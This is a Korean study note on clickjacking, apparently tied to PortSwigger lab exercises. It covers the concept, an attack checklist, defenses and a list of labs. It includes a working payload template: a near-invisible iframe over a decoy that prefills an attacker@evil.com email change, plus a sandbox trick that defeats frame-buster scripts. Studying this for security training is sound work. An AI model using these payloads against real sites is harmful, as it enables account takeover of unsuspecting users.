# 클릭재킹

- 원문 주제: Clickjacking
- 공식 랩 목록: [LABS.md](../../LABS.md#clickjacking)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

피해자가 보는 멀쩡한 페이지 위에, 공격자가 **투명하게 겹친 iframe**의 버튼을 대신 누르게 만드는 공격(UI redressing). 피해자는 자기 화면을 클릭한다고 믿지만 실제로는 숨겨진 대상 사이트의 버튼을 누른다.

CSRF와 달리 **클릭(사용자 상호작용)을 유도**하므로, CSRF 토큰이 있어도 피해자의 정상 세션으로 동작이 실행된다.

## 공격 흐름 / 체크리스트

1. 대상 페이지가 iframe에 실릴 수 있는지 확인한다(`X-Frame-Options`, CSP `frame-ancestors` 없음).
2. 대상을 iframe으로 불러와 투명하게(`opacity:0`) 만든다.
3. 그 아래에 유인용 콘텐츠("여기 클릭")를 둔다.
4. 대상의 버튼 위치에 유인 요소가 겹치도록 CSS로 정렬한다.
5. 필요하면 URL 파라미터로 폼을 미리 채워 둔다.
6. frame buster 스크립트가 있으면 `sandbox` 속성 등으로 무력화를 시도한다.

## 자주 쓰는 페이로드

```text
<style>
  iframe { position:absolute; top:0; left:0; width:800px; height:600px;
           opacity:0.0001; z-index:2; }
  #decoy { position:absolute; top:510px; left:60px; z-index:1; }
</style>
<div id="decoy">Click here</div>
<iframe src="https://VICTIM/account?email=attacker@evil.com"></iframe>

# frame buster 무력화
<iframe sandbox="allow-forms" src="..."></iframe>
```

## 방어 방법

- 응답에 `X-Frame-Options: DENY`(또는 SAMEORIGIN)를 보낸다.
- 더 권장: CSP `frame-ancestors 'none'`(또는 허용 도메인 지정).
- 민감한 동작에 추가 확인 단계를 둔다(클릭 한 번으로 끝나지 않게).

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [CSRF 토큰으로 보호된 기본 클릭재킹](https://portswigger.net/web-security/clickjacking/lab-basic-csrf-protected) |[풀이](01-basic-csrf-protected.md) |
| ⬜ | 🟢 초급 | [URL 파라미터로 폼 입력값을 미리 채우는 클릭재킹](https://portswigger.net/web-security/clickjacking/lab-prefilled-form-input) |[풀이](02-prefilled-form-input.md) |
| ⬜ | 🟢 초급 | [frame buster 스크립트가 있는 클릭재킹](https://portswigger.net/web-security/clickjacking/lab-frame-buster-script) |[풀이](03-frame-buster-script.md) |
| ⬜ | 🟡 중급 | [클릭재킹으로 DOM 기반 XSS 유발하기](https://portswigger.net/web-security/clickjacking/lab-exploiting-to-trigger-dom-based-xss) |[풀이](04-exploiting-to-trigger-dom-based-xss.md) |
| ⬜ | 🟡 중급 | [여러 단계로 이루어진 클릭재킹](https://portswigger.net/web-security/clickjacking/lab-multistep) |[풀이](05-multistep.md) |

## 참고

- [PortSwigger — Clickjacking](https://portswigger.net/web-security/clickjacking)
